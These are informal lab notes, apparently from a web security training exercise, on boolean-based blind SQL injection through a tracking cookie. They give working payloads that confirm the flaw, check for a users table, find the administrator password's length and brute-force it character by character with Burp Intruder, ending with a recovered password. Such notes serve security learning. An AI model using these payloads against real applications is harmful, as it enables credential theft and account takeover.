BLIND SQL

* vulnaterability parameter - tracking cookie

* 	End goal: 
* 1) Enumerate the password of the administrator
* 2) Login as administrator user


* ANALYSIS:

* 1)confirm that the parameter is vulnaterable to blind sql

* select tracking id from tracking table where 
* TRACKING cookie id is
* jlS1YeaxqDDnja4p

* if tracking id exists the query will return value welcome back

* select tracking id from the tracking table where tracking id ='jlS1YeaxqDDnja4p' and 1=1--
* this is true ---> got welcome back msg

* select tracking id from the tracking table where tracking id ='jlS1YeaxqDDnja4p' and 1=0--
* this is false and we wont get a welcome back msg


* 2) Confirm that we have a users table 

* select tracking id from the tracking table where tracking id ='jlS1YeaxqDDnja4p' and (select 'x' from users LIMIT 1)='x'--
* --->user table exists we got the welcome back msg


* select tracking id frim the tracking table where tracking id ='jlS1YeaxqDDnja4p' and (select username from users where username='administrator')='administrator'--

* ---> administrator user data exists we got welcome msg

* select tracking id frim the tracking table where tracking id ='jlS1YeaxqDDnja4p' and (select password from users where username='administrator')='??'--

* ---> we do not know the password so we cannot use the same method hence we need to find the lenth and the alphanumerical values in the password through burpsuite

* select tracking id frim the tracking table where tracking id ='jlS1YeaxqDDnja4p' and (select username from users where username='administrator' and LENGTH(password)>1)='administrator'--

* ---> through burp suite intruder we found the length of the password which is 20

* --> now to find the 20 charecters 


* select tracking id frim the tracking table where tracking id ='jlS1YeaxqDDnja4p	' and (select substring(password,1,1) from users where username='administrator')='a'--

* -----> the charecter was not a so we will need to do this for all the alphabets and all the numbers multiple times to find the whole 20 charecter password.....so we run it in burp suite to find the first charecter
* so we send to intruder, clear all, highlight charecter a and add, in payload select bruteforcer 

* the first charecter is r.....instead of doing this for 20 times we can do all at once with cluster bomb

* ra30yuuijafaseoe6nty -----> this is the final password.